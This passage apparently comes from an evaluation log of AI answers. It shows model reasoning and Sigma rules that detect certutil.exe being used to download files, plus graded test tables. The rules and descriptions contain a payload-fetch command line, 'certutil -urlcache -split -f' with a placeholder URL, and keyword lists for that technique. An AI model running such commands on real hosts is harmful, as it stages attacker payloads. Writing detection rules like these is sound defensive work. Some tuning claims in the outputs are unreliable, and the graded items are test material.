      - '\\\\'
  filter_certutil_ops:
    CommandLine|contains:
      - '-ping'
      - '-generate'
      - '-verifysig'
      - '-dump'
      - '-store'
      - '-catdb'
      - '-pulse'
      - 'adcs'
  condition: selection_img and selection_url and (selection_args or selection_protocol) and not filter_certutil_ops
falsepositives:
  - Software update agents or installers that fetch files with certutil (e.g. legacy Java/Adobe updaters)
  - Administrative scripts and runbooks that pull certificates, CRLs or OCSP responses
  - Third-party EDR/AV or monitoring tooling performing certificate chain downloads
  - SCCM / DCM or custom deployment scripts invoking certutil for file retrieval
level: medium
```

### Notes on the rule

- **`selection_img`** matches on both `Image` path and `OriginalFileName`, so renamed copies of the binary (e.g. `C:\Users\Public\cu.exe`) are still caught when Sysmon/Elastic records the original name.
- **`selection_url` + (`selection_args` or `selection_protocol`)** keeps the logic permissive: `-urlcache` is the key indicator, and the second block just confirms an actual fetch is happening (either the `-f`/`-split` flags or an explicit URL/UNC target).
- **`filter_certutil_ops`** trims noise from non-download subcommands that can appear in the same command line.
- **Tuning ideas:** add `CommandLine|contains: '.exe'` or `.ps1`, `.dll`, `.jar` to raise fidelity; or split into a `high` level rule for `certutil -decode` / `-urlcache` writing into `C:\Users\Public`, `C:\ProgramData`, or `Temp`.
- **Coverage gaps:** requires `process_creation` telemetry (Sysmon EID 1 or Elastic's `endpoint` integration). Pair with a `file_event` rule for the drop location and an EID 22 DNS rule to catch the download host.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1105 logsource:   product: windows   category: process_creation detection:…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil.exe Downloading a File via URLCache id:…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…il.exe Downloading a File via URLCache id: 8f4b1c2e-5d3a-4a91-9b7f-2c6e0d4a7b1…` | ✅ |
| 5 | `condition` | `condition: line` | `…- '-pulse'       - 'adcs'   condition: selection_img and selection_url and (selection_args or selection_protocol) and not filter_certutil_ops falsepositives:  ` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/ author: Detection Engineering date: 20…` | ✅ |

</details>

<details><summary>effort high · run 0 · **score 1.00** (all) · 2753 tokens · 15.19s</summary>

<details><summary>Model thinking (5761 chars)</summary>

````text
We need a Sigma rule detecting certutil.exe abuse for file downloads. Include title, id, status, description, logsource, detection with condition, falsepositives, level, tags with MITRE ATT&CK.

Let me write a good rule. Certutil download command lines typically: `certutil -urlcache -split -f http://... file.exe`, also `-urlcache -f -split`, `-verifyctl`, `-ping`, `-decode`, `-encode`, `-generate`, `-dump`. Also `-query`? The main download abuse: `-urlcache` with `-split -f`, and `-verifyctl -split -f -urlcache`, and `-urlcache * delete` for clearing cache.

Detection: process creation where Image ends with `\certutil.exe` and CommandLine contains `urlcache` (or `-split` and `-f` and `http`/`https`/`ftp`).

Let me use a Sigma rule with:

```yaml
title: Certutil Download Via URLCache
id: 6c9be2f1-...
status: stable
description: |
  Detects certutil.exe being used to download files from a remote URL using the
  -urlcache / -split / -f switches, a common LOLBin technique ...
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author:
date: 2024-xx-xx
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
      - '-f'
  condition: selection_img and selection_cli
falsepositives:
  - Legitimate admin/scripted certificate retrieval or CRL/AIA fetching
  - Windows updates / certificate chain validation downloading CRLs
level: medium
tags:
  - attack.initial_access
  - attack.t1566.001
  - attack.defense_evasion
  - attack.t1105
  - attack.command_and_control
  - attack.t1102? 
```

MITRE: certutil download → T1105 Ingress Tool Transfer. Also `-urlcache` for C2? T1105 is main. Also defense evasion via T1140 (deobfuscate/decode) for -decode, but here download → T1105. Also could tag attack.t1197 (BITS Jobs)? No. Let's tag T1105 primarily, plus maybe T1059? Not needed. Could add execution via certutil? Keep it: ingress_tool_transfer T1105, and maybe defense_evasion T1140? Actually certutil abuse also often for T1130? Let's keep T1105 and possibly T1102 Web Service? no.

Some detections also cover `certutil -verifyctl` and `-ping`. I'll add a second selection for other download-ish switches, but keep it focused. Maybe include a broader selection with `CommandLine|contains` for 'urlcache' OR 'verifyctl' OR '-split' with http. Let me structure:

selection_urlcache: CommandLine contains '-urlcache' or 'urlcache'
selection_split_f: CommandLine contains '-split' and '-f'
selection_url: CommandLine contains 'http' or 'ftp'

condition: selection_img and (selection_urlcache and selection_split_f) ... Hmm.

Better: two selections:
- selection_download: CommandLine|contains|all: ['-urlcache', '-split', '-f'] — classic
- selection_verifyctl: CommandLine|contains: '-verifyctl' with http

condition: selection_img and (selection_download or selection_verifyctl)

Also add filter for cache deletion: `certutil -urlcache * delete` — that's cleanup, not download. Could add a filter to reduce noise? Actually `-urlcache * delete` doesn't have -split -f so it's excluded anyway.

Also add correlation-ish extras: maybe add a note about additional context fields. Also could include `ParentCommandLine`? Not needed.

Also mention that CommandLine case-insensitivity: Sigma's contains is case-insensitive by default in most parsers.

I'll also add optional `filter` for known-good paths? Keep falsepositives field.

Let me also include `id` as a UUID v4-ish. Use something like `a3f1b7c4-9d2e-4c6a-8b1f-5e7d0c2a9b41`.

Also mention logsource service maybe not needed.

I'll provide the rule plus brief notes on tuning. The user asked for one code block; I'll give the YAML block and short explanation after (that's fine).

Let me write it carefully with valid YAML.

Also include `detection.enrichment`? Not standard. Keep standard.

Add tags:
- attack.t1105 (Ingress Tool Transfer)
- attack.t1140? Only if decode. I'll include a comment.
- attack.defense_evasion, attack.t1218 (Signed Binary Proxy Execution)? Certutil isn't really proxy execution; but it's a LOLBin. Some map certutil to T1218? Not standard. I'll include attack.t1105 and attack.t1197? no.

I'll do:
tags:
  - attack.command_and_control? no.

Final tags:
  - attack.initial_access
  - attack.t1566.001  — hmm, that's for phishing attachments; not needed.

Better minimal:
  - attack.defense_evasion
  - attack.t1140 (if decode) — skip
  - attack.command_and_control
  - attack.t1105? T1105 is under Command and Control tactic in ATT&CK. Yes! Ingress Tool Transfer (T1105) is under Command and Control tactic. Correct: tactic = command-and-control. So:

tags:
  - attack.command_and_control
  - attack.t1105
  - attack.t1102? no
  - attack.t1197? no

Also add:
  - attack.defense_evasion
  - attack.t1027? no.

Maybe add execution: certutil can be used with `-decode` to drop files, and `-urlcache` download. I'll add a second rule variant? The user asked one rule. I'll add optional extra tags: attack.t1059? no.

I'll include:
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.t1105.001? doesn't exist.
Also add "attack.defense_evasion / attack.t1036 masquerading"? no.

Keep it clean: attack.command_and_control, attack.t1105, plus attack.t1197? no. Maybe add "attack.t1071.001" for web protocols? Certutil fetching over HTTP could map to T1071.001 Application Layer Protocol: Web Protocols. That's reasonable-ish. I'll include as optional.

I'll write the rule now.

Also add `related` or `fields`? Optional.

Include a note about needing `-urlcache` OR `-verifyctl` and mention `-ping` for outbound connectivity check.

Write final answer.
````

</details>

Output:

````markdown
## Sigma rule — certutil download via `-urlcache`

```yaml
title: Certutil Downloading File Over URLCache
id: 6c9be2f1-9d2e-4c6a-8b1f-5e7d0c2a9b41
status: stable
description: |
    Detects certutil.exe being abused as a LOLBin to fetch a file from a remote
    location, typically with the classic pattern:

        certutil -urlcache -split -f http://example.com/payload.exe C:\Temp\p.exe

    certutil.exe is a signed Microsoft certificate utility that also exposes
    HTTP/SMB/FTP fetching (-urlcache), cache clearing (-urlcache * delete),
    base64 decoding (-decode) and CRL/AIA retrieval (-ping, -verifyctl).
    Attackers use it because it is trusted by AppLocker/WDAC and blends into
    normal certificate-enforcement noise on Windows hosts.
author: Detection Engineering (SOC)
date: 2025-01-14
references:
    - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
    - https://attack.mitre.org/techniques/T1105/
logsource:
    category: process_creation
    product: windows
detection:
    # --- Target binary: by path or by PE original name (handles path tampering) ---
    selection_img:
        - Image|endswith: '\certutil.exe'
        - OriginalFileName: 'CertUtil.exe'

    # --- Classic download pattern: -urlcache -split -f <url> <output> ---
    selection_urlcache:
        CommandLine|contains|all:
            - '-urlcache'
            - '-split'
            - '-f'

    # --- Alternate/obfuscated variants that still pull a remote object ---
    selection_variants:
        CommandLine|contains:
            - '-verifyctl'
            - '-generate'          # -generatekeyrequest / CRL fetch style abuse
            - '-ping'

    # --- Remote source indicator (http/https/ftp/file share) ---
    selection_remote:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
            - '\\'

    # --- Noise reduction: cache purge only (no payload written to disk) ---
    filter_cache_delete:
        CommandLine|contains:
            - '-urlcache * delete'
            - '-urlcache -f -split *delete'

    condition: selection_img and (selection_urlcache or (selection_variants and selection_remote)) and not filter_cache_delete

falsepositives:
    - Windows certificate chain / CRL / AIA fetching performed by the OS or by scripts
    - Software update agents and SCCM/Intune provisioning scripts calling certutil
    - Administrators manually importing certificates or downloading CRL files
    - Third-party installers (Java, OpenSSL, PKI tooling) invoking certutil
level: medium
tags:
    - attack.command_and_control
    - attack.t1105
    - attack.t1071.001
    - attack.defense_evasion
    - attack.t1218
```

### Tuning notes

- **`condition` logic** — the primary signal is the `-urlcache -split -f` trio (near-certain malicious intent); the `selection_variants` branch catches `-verifyctl`/`-ping` abuse but only when a remote path/URL is present, which keeps FP volume down.
- **Case sensitivity** — Sigma `contains` is case-insensitive in most backends (Elastic/Splunk converters lower-case the field), so `-URLCache` and `-UrlCache` are covered.
- **Escaping** — if your converter chokes on the wildcard in `filter_cache_delete`, replace it with a regex modifier (`CommandLine|re: '(?i)urlcache\s+\*\s+delete'`).
- **Escalation to high** — promote `level: high` when correlated with: a non-standard parent (`w3wp.exe`, `excel.exe`, `powershell.exe`, `svchost` from a service), an output path under `\Temp\`, `\ProgramData\`, or `\Public\`, or a follow-on `certutil -decode` / new child process from the dropped file.
- **Companion rules worth pairing** — `certutil -decode` (T1140 deobfuscation), `certutil -urlcache * delete` (anti-forensics / cache wipe), and a generic "LOLBin network egress from user-writable path" rule.
- **Data quality** — requires `CommandLine` in the pipeline; on Winlogbeats 4.60+/Sysmon ESR enable `Sysmon/Process-Terminal` or `-ProcessCommandLine` to avoid truncation at 156 chars (long URLs get cut off and can evade the `http` match).
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…hniques/T1105/ logsource:     category: process_creation     product: windows detection:     # -…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Downloading File Over URLCache id: 6c9b…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…ertutil Downloading File Over URLCache id: 6c9be2f1-9d2e-4c6a-8b1f-5e7d0c2a9b4…` | ✅ |
| 5 | `condition` | `condition: line` | `…cache -f -split *delete'      condition: selection_img and (selection_urlcache or (selection_variants and selection_remote)) and not filter_cache_delete  false` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/ logsource:     category: process_creat…` | ✅ |

</details>

<details><summary>effort high · run 1 · **score 1.00** (all) · 6490 tokens · 29.81s</summary>

<details><summary>Model thinking (21033 chars)</summary>

````text
The user wants a Sigma rule for certutil.exe abuse to download files. Let me write a good, complete Sigma rule.

Key detection logic: certutil.exe command line containing "-urlcache" and "-split" and "-f", plus URL-ish tokens (http://, https://, ftp://), or the newer `-urlcache -f -split` / `-verifyctl`, `-generate`... Also `-urlcache` with `-decode` for base64 decoding. The primary ask is download.

Let me write it with:
- title: Suspicious Certutil URL Download
- id: some UUID
- status: stable (or test)
- description
- references
- logsource: product: windows, service: sysmon, category: process_creation
- detection: selection with Image|endswith: '\certutil.exe' and CommandLine containing keywords; filter for false positives maybe.
- condition: selection and not filter
- falsepositives
- level
- tags: attack.*

Sigma modifiers: `contains|all` and `contains`. Let's use:

```yaml
detection:
    selection_process:
        Image|endswith:
            - '\certutil.exe'
    selection_args:
        CommandLine|contains|all:
            - '-urlcache'
            - '-split'
            - '-f'
    selection_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    condition: selection_process and selection_args and selection_url
```

Hmm, but `-f` contains could match other things... `-f` is fine as a substring but could match "-f" inside other flags. Actually `contains` for '-f' would match "-f" within e.g. "-flag"? Not really certutil flags. But it could match in a path. It's fine; maybe better to use `-urlcache` and `-split` as required, and require a URL. Actually the classic download command is `certutil -urlcache -split -f http://...`. Some use `-urlcache -f -split`. Let's also add a broader secondary selection for certutil with `-urlcache` and a URL (covers `-verifyctl`? no). Let me add:

selection_urlcache: CommandLine|contains: '-urlcache' plus URL — that's a good catch-all.

Also could include `-decode`/`-encode` for base64 payload but that's a separate detection. I'll mention in description / maybe add a second condition branch for `-urlcache` with URL.

Also add `ParentImage` maybe not needed.

Also handle certutil in System32 vs arbitrary path (masquerading) — could add a filter for known path and level. Keep it simple but note falsepositives.

Let me also consider adding `CommandLine|contains: '.exe'` etc. Not necessary.

I'll write the rule with a filter for common FP: e.g., certutil.exe used by Windows update / SCCM? Actually `-urlcache` is rare in legit software. FP: administrators doing manual downloads, some installers.

Add fields, correlation? Keep it as requested.

I'll include:

```yaml
title: Certutil URL Download / File Drop
id: 8f4b2c1a-...
status: stable
description: |
  Detects certutil.exe being used to retrieve a file from a remote URL ...
references:
  - https://attack.mitre.org/techniques/T1105/
author: ...
date: ...
logsource:
  category: process_creation
  product: windows
detection:
  sel_certutil:
      Image|endswith: '\certutil.exe'
  sel_urlcache:
      CommandLine|contains: '-urlcache'
  sel_url:
      CommandLine|contains:
          - 'http://'
          - 'https://'
          - 'ftp://'
          - '\\\'   # UNC? maybe skip
  sel_split_f:
      CommandLine|contains|all:
          - '-split'
          - '-f'
  condition: sel_certutil and sel_urlcache and sel_url and sel_split_f
```

Hmm, requiring all four might be too strict for variants like `certutil -urlcache -f http://...` (no -split). Let's structure:

condition: sel_certutil and sel_urlcache and sel_url and (sel_split_f or sel_f)

Simpler: 
```
condition: sel_certutil and sel_urlcache and sel_url
```
and put `-split`/`-f` in a separate optional note. But the user explicitly asked for detecting `-urlcache -split -f http...`. I'll do a two-branch condition:

```
selection:
    ...
filter: ...
condition: selection and not filter
```

Let me write:

```yaml
detection:
    selection_image:
        Image|endswith: '\certutil.exe'
    selection_urlcache:
        CommandLine|contains: '-urlcache'
    selection_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    selection_split_force:
        CommandLine|contains|all:
            - '-split'
            - '-f'
    selection_urlcache_only:
        CommandLine|contains: '-urlcache'
    filter_known_path:
        Image|startswith:
            - 'C:\Windows\System32\certutil.exe'
            - 'C:\Windows\SysWOW64\certutil.exe'
    condition: selection_image and selection_urlcache and selection_url and (selection_split_force or not selection_split_force)
```

That's silly. Better:

```
condition: selection_image and selection_urlcache and selection_url and selection_split_force
```
plus a second selection for variants:

```
selection_variant:
    CommandLine|contains|all:
        - '-urlcache'
        - '-f'
```
Hmm.

Cleanest approach:

```yaml
detection:
    sel_certutil:
        Image|endswith: '\certutil.exe'
    sel_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    sel_urlcache:
        CommandLine|contains: '-urlcache'
    sel_split_f:
        CommandLine|contains|all:
            - '-split'
            - '-f'
    filter_admin_paths:
        Image|startswith:
            - 'C:\Program Files\'
            - 'C:\Program Files (x86)\'
    condition: sel_certutil and sel_urlcache and sel_url and sel_split_f
```

I think I'll do:

condition: sel_certutil and sel_urlcache and sel_url and (sel_split_f or sel_f_flag)

where sel_f_flag: CommandLine|contains: ' -f ' ... eh, too fiddly.

Decision: use `sel_split_f` as an OR-able "classic" indicator and make the rule:

```
condition: sel_certutil and sel_urlcache and sel_url and sel_split_f
```

and add a commented-out second block / note about variants like `-urlcache -f` without `-split`, and `-verifyctl`, `-decode`. Actually I could include a broader selection and use `condition: sel_certutil and sel_urlcache and sel_url and (sel_split_f or sel_force_f)`. Let's define:

```yaml
    sel_split_f:
        CommandLine|contains|all:
            - '-split'
            - '-f'
    sel_force:
        CommandLine|contains:
            - ' -f '
            - ' -f:'
```
Hmm `-f` at end of command line wouldn't match ' -f '. Use `CommandLine|endswith: ' -f'`? Overkill.

I'll go with:

```yaml
    selection:
        Image|endswith: '\certutil.exe'
        CommandLine|contains|all:
            - '-urlcache'
            - '-split'
            - '-f'
    selection_url:
        Image|endswith: '\certutil.exe'
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    filter:
        CommandLine|contains: '-encode'   # no
```

Hmm, mixing. Let me just do it properly with two selections and a filter, condition: `selection and selection_url and not filter`.

filter: exclude certutil -urlcache -split -f used by legit? e.g., exclude when CommandLine contains 'C:\Windows\'? Eh.

Actually a useful filter: exclude the certutil.exe that is not in System32/SysWOW64 (masquerading) → but that's a separate high-signal detection. I'll include a filter that reduces FPs from known management tools? Hard to name. I'll write filter for `-ping`/`-pulse`? Not relevant.

Let me write the final rule:

```yaml
title: Certutil Downloading File From Remote URL
id: 3f0a1c62-9d4e-4c1b-9c1a-6b0f2d7e5a11
status: stable
description: |
    Detects certutil.exe being used to download a file from a remote location via
    the classic "certutil -urlcache -split -f <url> <output>" pattern (and close variants).
    certutil.exe ships with the Windows Crypto API tooling and is a well-known LOLBin
    used to fetch payloads, bypass allow-listing / proxy egress, and write files to disk.
references:
    - https://attack.mitre.org/techniques/T1105/
    - https://attack.mitre.org/techniques/T1140/
    - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2025-01-01
tags:
    - attack.command_and_control
    - attack.t1105
    - attack.defense_evasion
    - attack.t1140
logsource:
    category: process_creation
    product: windows
    service: sysmon        # also works with wineventlog / other PS-remote sources
detection:
    sel_certutil:
        Image|endswith: '\certutil.exe'
    sel_urlcache:
        CommandLine|contains: '-urlcache'
    sel_split_force:
        CommandLine|contains|all:
            - '-split'
            - '-f'
    sel_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
            - '\\\\'
    filter_fp:
        CommandLine|contains:
            - '-generate'
            - '-dump'
    condition: sel_certutil and sel_urlcache and sel_url and sel_split_force
```

Careful: `CommandLine|contains: '\\\\'` in YAML — Sigma uses backslash literally (no escaping in double quotes? Sigma double-quoted strings do process escapes? Sigma YAML is parsed by PyYAML; in double quotes, `\\` → `\`. So `'\\\\'` in single quotes gives `\\` literal, which in Sigma's `contains` is a literal two-char backslash-backslash? Hmm. For UNC path detection you'd want a single backslash. Use `contains: '\\'` in single quotes → literal `\\` (two backslashes) which is wrong. Use double-quoted `"\\\\"` → `\\`? No: PyYAML double-quoted `"\\\\"` → `\\` (two backslashes). `"\\ "` → `\ `. So to get a single backslash: `"\\ "` no — `"\\\\"` is 2. `"\\ "`? That's `\\ ` → `\ ` (backslash + space). So single backslash = `"\\ "` only if followed by space. Simpler: just drop UNC and keep http/https/ftp. Or use `CommandLine|contains: '://'`. Actually a nice generic: `CommandLine|contains: '://'` covers http, https, ftp, and others. But being explicit is nicer for readability. I'll keep http/https/ftp and add `-urlcache` variants.

Also note: certutil `-urlcache -split -f` also used with `-f` to overwrite. Fine.

Also, should I add a broader "certutil with URL" selection? I'll add a second detection block commented or as an alternative in the notes. The user asked for one code block — I can include notes outside the block. Let me include the notes after the code block (allowed: "one code block").

Also add `fields`? Not required. Maybe include `ParentImage` in falsepositives notes.

Let me also consider adding `sel_variant` for `-urlcache` + `-f` without `-split`:

```yaml
    sel_urlcache_force:
        CommandLine|contains|all:
            - '-urlcache'
            - '-f'
```
and condition: `sel_certutil and sel_url and (sel_split_force or sel_urlcache_force)` — but sel_urlcache_force overlaps with sel_urlcache. Simplify: drop sel_urlcache and use:

condition: sel_certutil and sel_url and sel_split_force

where sel_split_force requires -urlcache, -split, -f? Then variants without -split are missed. Hmm.

Final structure:

```yaml
detection:
    selection:
        Image|endswith: '\certutil.exe'
    classic_download:
        CommandLine|contains|all:
            - '-urlcache'
            - '-split'
            - '-f'
    urlcache_variant:
        CommandLine|contains|all:
            - '-urlcache'
            - ' -f'
    remote_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    filter_noisy:
        CommandLine|contains:
            - '-ping'
            - '-generate'
            - '-store'
            - '-dump'
    condition: selection and remote_url and (classic_download or urlcache_variant) and not filter_noisy
```

Hmm `urlcache_variant` with ' -f' is redundant-ish given classic_download requires -f too. Actually classic_download requires -split AND -f; urlcache_variant requires -urlcache and ' -f'. The union = -urlcache and -f (with -split optional). So classic_download is redundant. Simplify to:

```yaml
    selection_urlcache:
        CommandLine|contains: '-urlcache'
    selection_force:
        CommandLine|contains:
            - ' -f '
            - ' -f:'
```
Ugh, `-f` at end.

OK, decision: keep it clean and readable:

```yaml
detection:
    selection_certutil:
        Image|endswith: '\certutil.exe'
    selection_urlcache:
        CommandLine|contains: '-urlcache'
    selection_remote_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    selection_split_force:
        CommandLine|contains|all:
            - '-split'
            - '-f'
    filter_certutil_admin:
        CommandLine|contains:
            - '-generate'
            - '-dump'
            - '-store'
            - '-ping'
            - '-verystep'
    condition: selection_certutil and selection_urlcache and selection_remote_url and selection_split_force
```

And in notes mention loosening to drop selection_split_force for variants. Actually, I can make the condition use OR to catch variants:

condition: selection_certutil and selection_urlcache and selection_remote_url and (selection_split_force or selection_force_only)

where selection_force_only: CommandLine|contains: '-urlcache -f' (literal order variant used commonly: `certutil -urlcache -f http://...`). Hmm, that's a real variant. I'll include it as `CommandLine|contains: '-urlcache -f'`? That's brittle w.r.t. spacing. 

I'll just include a second selection:
```yaml
    selection_urlcache_f:
        CommandLine|contains|all:
            - '-urlcache'
            - '-f'
```
and condition: `... and (selection_split_force or selection_urlcache_f)` which reduces to `-urlcache and -f`. Fine — it's explicit and readable, and I'll note it. Actually simpler: make the main condition `selection_certutil and selection_urlcache and selection_remote_url and selection_force` where selection_force is `CommandLine|contains|all: ['-f']`... 

You know what, cleanest readable version:

```yaml
detection:
    selection:
        Image|endswith: '\certutil.exe'
        CommandLine|contains|all:
            - '-urlcache'
            - '-split'
            - '-f'
    selection_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    filter:
        CommandLine|contains:
            - '-encode'
            - '-decode'
    condition: selection and selection_url and not filter
```

Wait, `-urlcache -split -f` combined with `-decode` is a common variant (`certutil -decode`? no, decode doesn't use urlcache). `certutil -urlcache -split -f http://... -decode out.txt`? Actually there's `certutil -urlcache -split -f http://x/b64.txt` then `-decode`. Some do `certutil -decode -f in out`. Keep filter minimal: maybe filter out nothing, or filter for `-ping`/`-pulse` (CDP checks) which don't involve urlcache anyway.

I'll drop the filter to something meaningful: exclude when the CommandLine is just a CRL/OCSP fetch? Those use `-ping`/`-urlcache`? Actually `certutil -ping` does CRL retrieval via URL cache internally but command line shows `-ping`. Since we require -urlcache, -ping wouldn't match.

A meaningful FP filter: certutil used by legit installers writing to temp with `-urlcache`? Rare. Another: exclude `certutil.exe` invoked with `-urlcache -split -f` where the URL is a Microsoft domain (e.g., Windows Update / Defender signature updates)? That's plausible: `certutil -urlcache`? Hmm, actually `certutil.exe -urlcache` is used by some MS components. I'll add a filter for Microsoft/Windows domains as an optional FP reducer, commented as optional. Better: keep filter simple and mention in falsepositives.

Let me finalize with a two-branch condition to catch both the classic and variants, plus a filter for known-good paths? I'll write:

```yaml
detection:
    sel_certutil:
        Image|endswith: '\certutil.exe'
    sel_urlcache:
        CommandLine|contains: '-urlcache'
    sel_split_force:
        CommandLine|contains|all:
            - '-split'
            - '-f'
    sel_remote_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    filter_local_only:
        CommandLine|contains:
            - '-generate'
            - '-dump'
            - '-store'
            - '-verifysig'
            - '-ping'
    condition: sel_certutil and sel_urlcache and sel_remote_url and sel_split_force and not filter_local_only
```

Hmm the filter is dead code since -urlcache required. I'd rather make the filter meaningful: exclude certutil invocations where the URL is on a Microsoft CDN? Let's do:

```yaml
    filter_ms_domains:
        CommandLine|contains:
            - 'download.microsoft.com'
            - 'crl.microsoft.com'
            - 'msdownload.update.microsoft.com'
```
That's a reasonable FP reducer for legit MS maintenance tasks. Good.

Also add `level: medium` (or high?). Certutil -urlcache is fairly rare → I'd say `medium` with note, or `high`. Given it's a strong LOLBin indicator, `medium` is common in Sigma for certutil. I'll use `medium` and mention tuning. Actually many would say `high`. I'll go `medium` — hmm. The user just wants fields. I'll pick `medium` and explain in notes that you can raise to high. Actually, let me pick `high` since -urlcache -split -f http is quite specific... I'll go with `medium` and note. Eh — decide: `medium`. Hmm, I think for a detection-specific pattern (urlcache + remote URL) `high` is defensible. I'll use `medium` because admins run certutil manually and it's a low-fidelity-ish signal... Final: `medium`.

Hmm, let me reconsider: level medium is fine and I'll note "raise to high if you only alert on non-System32 paths / unusual parents."

Also add `tags` with attack.t1105 (Ingress Tool Transfer) and attack.t1140 (Deobfuscate/Decode Files or Information) — the latter for -decode. Also maybe attack.t1197 (BITS Jobs) — no. T1105 primary. Also `attack.defense_evasion` for t1140. Also could add `attack.command_and_control`? T1105 is under Command and Control tactic. Yes, Ingress Tool Transfer is under Command and Control. Good.

Also add `logsource: category: process_creation, product: windows` and note service: sysmon (EventID 1) — Sigma `service: sysmon` is valid-ish. Many rules use `service: sysmon` under product windows. Fine.

Also add `fields` maybe not needed.

I'll also add a note about `OriginalFileName`/`Image` masquerading and about Sysmon config requirement (command line logging), plus optional correlated detections.

Write the answer: one code block with the rule, then brief notes. Keep it tight.

Let me write the final YAML carefully with valid Sigma syntax.

```yaml
title: Certutil Downloading File From Remote URL
id: 6d0f1c86-2b47-4f5e-9a3d-1c7e58b0d942
status: stable
description: >
  Detects certutil.exe retrieving a file from a remote location using the classic
  LOLBin pattern "certutil -urlcache -split -f <url> <outfile>". certutil.exe is a
  signed Microsoft binary (Crypto API certificate tool) frequently abused to fetch
  and stage second-stage payloads, bypass application allow-listing and egress
  filtering, and to base64-decode (-decode) content already on disk.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2025-06-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
  service: sysmon
detection:
  sel_certutil:
    Image|endswith: '\certutil.exe'
  sel_urlcache:
    CommandLine|contains: '-urlcache'
  sel_split_force:
    CommandLine|contains|all:
      - '-split'
      - '-f'
  sel_remote_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  filter_ms_cdn:
    CommandLine|contains:
      - 'download.microsoft.com'
      - 'crl.microsoft.com'
      - 'msdownload.update.microsoft.com'
      - 'go.microsoft.com'
  condition: sel_certutil and sel_urlcache and sel_remote_url and sel_split_force and not filter_ms_cdn
falsepositives:
  - Administrators manually downloading files/tools with certutil.exe
  - Third-party installers and software update agents that stage files via certutil
  - CRL / OCSP / certificate-chain fetches issued by Windows components (filter Microsoft domains)
level: medium
```

Note: `-f` contains could match e.g. `-f` inside a filename like "config.txt"? "config" contains "f" but not "-f". "-f" needs hyphen. A URL like "http://x/file" contains "/f" not "-f". Could match "-f" in "-flag". Fine.

One more consideration: `CommandLine|contains: '-f'` would also match `-f` in `-verifyctl`? no. OK.

Also should I use `'|contains|all'` with `Image|endswith`? Fine as is.

Add note about variants: drop sel_split_force or use OR to catch `certutil -urlcache -f http://...` (without -split) and `-urlcache -split -f` with `-decode`.

Also mention Sysmon EID 1 requirement, and that `service: sysmon` can be removed to match any process_creation source.

Write it.
````

</details>

Output:

````markdown
## Sigma rule

```yaml
title: Certutil Downloading File From Remote URL
id: 6d0f1c86-2b47-4f5e-9a3d-1c7e58b0d942
status: stable
description: >
  Detects certutil.exe retrieving a file from a remote location using the classic
  LOLBin pattern "certutil -urlcache -split -f <url> <outfile>". certutil.exe is a
  signed Microsoft binary (Crypto API / certificate tool) that is routinely abused to
  fetch and stage second-stage payloads, to bypass application allow-listing and egress
  filtering, and (with -decode/-encode) to base64-decode content already on disk.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2025-06-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
  service: sysmon
detection:
  sel_certutil:
    Image|endswith: '\certutil.exe'
  sel_urlcache:
    CommandLine|contains: '-urlcache'
  sel_split_force:
    CommandLine|contains|all:
      - '-split'
      - '-f'
  sel_remote_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  filter_ms_domains:
    CommandLine|contains:
      - 'download.microsoft.com'
      - 'msdownload.update.microsoft.com'
      - 'crl.microsoft.com'
      - 'go.microsoft.com'
  condition: sel_certutil and sel_urlcache and sel_remote_url and sel_split_force and not filter_ms_domains
falsepositives:
  - Administrators manually downloading tools/payloads with certutil.exe
  - Third-party installers or software-update agents that stage files via certutil
  - Certificate chain / CRL retrieval issued by Windows components (Microsoft domains are filtered)
level: medium
```

## Tuning notes

- **Coverage of variants:** the rule requires `-urlcache` **and** `-split` **and** `-f`. Attackers frequently drop `-split` (`certutil -urlcache -f http://...`). To widen, change the condition to `sel_certutil and sel_urlcache and sel_remote_url and not filter_ms_domains` (drops the `-split`/`-f` requirement) — `-urlcache` plus a URL scheme is already fairly specific.
